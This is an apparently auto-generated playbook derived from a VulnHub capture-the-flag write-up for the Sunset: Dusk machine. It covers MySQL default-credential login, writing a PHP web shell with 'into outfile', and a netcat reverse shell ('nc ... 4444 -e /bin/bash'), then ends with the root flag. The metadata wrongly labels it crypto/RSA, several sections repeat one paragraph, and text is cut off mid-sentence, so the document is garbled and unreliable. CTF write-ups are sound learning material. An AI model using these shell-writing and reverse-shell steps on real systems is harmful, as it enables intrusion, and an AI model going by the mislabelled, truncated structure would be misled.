# Sunset: Dusk

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1F3BBA587CDFE8EA`
> Repository: ChrisPritchard/ctf-writeups
> Original path: vulnhub/05-sunset-dusk.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/vulnhub/05-sunset-dusk.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

An intense nmap scan revealed: 80 is just the default debian page again, but 8080 seems to be a php server running off /var/tmp, listing its files and running the index.php file there. Looks pretty juicy. nikto on either failed: nothing interesting on the default page, and 8080 is basically just a ftp listing. Speaking of, ftp did not allow anonymous access. Neither did the mysql endpoint. Playing around with SMTP didn't achieve much. Ultimately a scan with legion, and a check for default credentials, revealed mysql used root:password.

## Concept

An intense nmap scan revealed: 80 is just the default debian page again, but 8080 seems to be a php server running off /var/tmp, listing its files and running the index.php file there. Looks pretty juicy. nikto on either failed: nothing interesting on the default page, and 8080 is basically just a ftp listing. Speaking of, ftp did not allow anonymous access. Neither did the mysql endpoint. Playing around with SMTP didn't achieve much. Ultimately a scan with legion, and a check for default credentials, revealed mysql used root:password.

## Objective

Reproduce the documented solution for Sunset: Dusk and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reconnaissance
- MySQL to create php shell, then reverse netcat.
- On machine enumeration
- Server resetting (a dead end)

## Tools

nmap, nikto, netcat, python, file, docker

## Phases

### recon: Reconnaissance

An intense nmap scan revealed: 80 is just the default debian page again, but 8080 seems to be a php server running off /var/tmp, listing its files and running the index.php file there. Looks pretty juicy. nikto on either failed: nothing interesting on the default page, and 8080 is basically just a ftp listing. Speaking of, ftp did not allow anonymous access. Neither did the mysql endpoint. Playing around with SMTP didn't achieve much. Ultimately a scan with legion, and a check for default creden

**Expected:** PORT     STATE SERVICE VERSION
21/tcp   open  ftp     pyftpdlib 1.5.5
| ftp-syst: 
|   STAT: 
| FTP server status:
|  Connected to: {target_ip}:21
|  Waiting for username.
|  TYPE: ASCII; STRUcture: File; MODE: Stream
|  Data connection closed.
|_End of status.
22/tcp   open  ssh     OpenSSH 7.9p1 Debian 10+deb10u1 (protocol 2.0)
| ssh-hostkey: 
|   2048 b5:ff:69:2a:03:fd:6d:04:ed:2a:06:aa:bf:b2:6a:7c (RSA)
|   256 0b:6f:20:d6:7c:6c:84:be:d8:40:61:69:a2:c6:e8:8a (ECDSA)
|_  256 85:ff:47:d9:92:50:cb:f7:44:6c:b4:f4:5c:e9:1c:ed (ED25519)
25/tcp   open  smtp    Postfix smtpd
|_smtp-commands: dusk.dusk, PIPELINING, SIZE 10240000, VRFY, ETRN, STARTTLS, ENHANCEDSTATUSCODES, 8BITMIME, DSN, SMTPUTF8, CHUNKING, 
| ssl-cert: Subject: commonName=dusk.dusk
| Subject Alternative Name: DNS:dusk.dusk
| Not valid before: 2019-11-27T21:09:14
|_Not valid after:  2029-11-24T21:09:14
|_ssl-date: TLS randomness does not represent time
80/tcp   open  http    Apache httpd 2.4.38 ((Debian))
|_http-server-head

### exploitation: MySQL to create php shell, then reverse netcat.

The following command got me in to mysql: mysql -u root -p -h {target_ip} followed by entering the password password. I browsed around for a bit, but found nothing. However, given the :8080 site was a PHP cli site which helpfully listed its exact location on the page, I tried the 'into outfile' trick and it worked: Then going to the php site, sure enough cmd.php was there. Browsing to it with {target_ip}:8080/cmd.php?cmd=ls ran ls successfully. Time for a reverse netcat shell! {target_ip}:808

Documented artifact:
MariaDB [(none)]> select '' into outfile '/var/tmp/cmd.php';
Query OK, 1 row affected (0.001 sec)

### enumeration: On machine enumeration

As www-data, I ran sudo -l: ping and sl won't provide anything. make looked promising, but even though I can execute commands with it they don't run as dusk, just me as www-data.

Documented artifact:
Matching Defaults entries for www-data on dusk:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User www-data may run the following commands on dusk:
    (dusk) NOPASSWD: /usr/bin/ping, /usr/bin/make, /usr/bin/sl

### analysis: Server resetting (a dead end)

However, given this server has smtp, I browsed to /var/spool/mail and found three files, for dusk, root and www-data. I copied this into /var/tmp so I could read it better, and it contains many messages that are identical (except for time): Later it switches the dir from /tmp/ to /var/tmp. There was an email every minute. To me, this looked like dusk is trying to start a php webserver, but can't because www-data already has. I ran ps -U www-data -o "%P %c %a" to see the running commands www-data

Documented artifact:
PPID COMMAND         COMMAND
  651 apache2         /usr/sbin/apache2 -k start
  651 apache2         /usr/sbin/apache2 -k start
  651 apache2         /usr/sbin/apache2 -k start
  651 apache2         /usr/sbin/apache2 -k start
  651 apache2         /usr/sbin/apache2 -k start
 1141 sh              /bin/sh -c /usr/bin/php -S 0.0.0.0:8080 -t /var/tmp
 1143 php             /usr/bin/php -S 0.0.0.0:8080 -t /var/tmp
  651 apache2         /usr/sbin/apache2 -k start
 1146 sh              sh -c nc {target_ip} 4444 -e /bin/bash
 1517 bash            bash
 1518 python          python -c import pty;pty.spawn('/bin/bash');
 1528 bash            /bin/bash
 1529 ps              ps -U www-data -o %P %c %a

**Expected:** From www-data@dusk.dusk  Sat Nov 30 17:50:02 2019
Return-Path: 
X-Original-To: www-data
Delivered-To: www-data@dusk.dusk
Received: by dusk.dusk (Postfix, from userid 33)
	id 17C671824; Sat, 30 Nov 2019 17:50:01 -0500 (EST)
From: root@dusk.dusk (Cron Daemon)
To: www-data@dusk.dusk
Subject: Cron  /usr/bin/php -S {target_ip}:8080 -t /tmp
MIME-Version: 1.0
Content-Type: text/plain; charset=UTF-8
Content-Transfer-Encoding: 8bit
X-Cron-Env: 
X-Cron-Env: 
X-Cron-Env: 
X-Cron-Env: 
Message-Id: 
Date: Sat, 30 Nov 2019 17:50:01 -0500 (EST)

[Sat Nov 30 17:50:01 2019] Failed to listen on {target_ip}:8080 (reason: Address already in use)

### recon: Recon as dusk, docker and win!

dusk couldn't run sudo -l. There was also nothing in their user dir of use. I used a find command to find everything they owned and there was nothing useful. Their mail inbox contained only a test email I had sent the previous day. Ultimately I ran linenum.sh (using nano to create it) and found that docker was running on the host, with dusk as a group member! Problem was, no containers were running and no images were available, and I had setup the vm so it couldn't access the net as a precaution

```bash
/tmp # cat root.txt
Congratulations on successfully completing the challenge! I hope you enjoyed as much as i did while creating such device.
Send me some feedback at @whitecr0wz!

                         .'  .-.'__.-----.\
                        /    `-'(__--'
                      .'       `. _ `--._
                     /            .`--'''`
                    /           .'
                 _.'-.         J
                /    J         F
              .'     F        J
             /      /         /-.
            /      /         /   \
           /      /         J    |
          /      /          /   /
         /   /  /          J   /
        /   /  /           /-'/
       /   / -'           /  /
      J   / /            / .'
      / -'-'   /        /-'
     (/|      |        /
      /.'   ) | _.--  /
     //     < \/   (  |
    //       `.\    `.`.
   //     ___/ \ `-.  `.`.
   - ----'      )|`.\)  `-))\-')
                '   )     ')/

Until then!

8930fa079a510ee880fe047d40dc613e
```

## Failed Approaches / Negative Results

- However, given this server has smtp, I browsed to /var/spool/mail and found three files, for dusk, root and www-data. I copied this into /var/tmp so I could read it better, and it contains many messages that are identical (except for time): Later it switches the dir from /tmp/ to /var/tmp. There was an email every minute. To me, this looked like dusk is trying to start a php webserver, but can't because www-data already has. I ran ps -U www-data -o "%P %c %a" to see the running commands www-data has done: In theory, if I killed 1141 or 1143, above, then the cron job should start a new server a

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `vulnhub/05-sunset-dusk.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/vulnhub/05-sunset-dusk.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
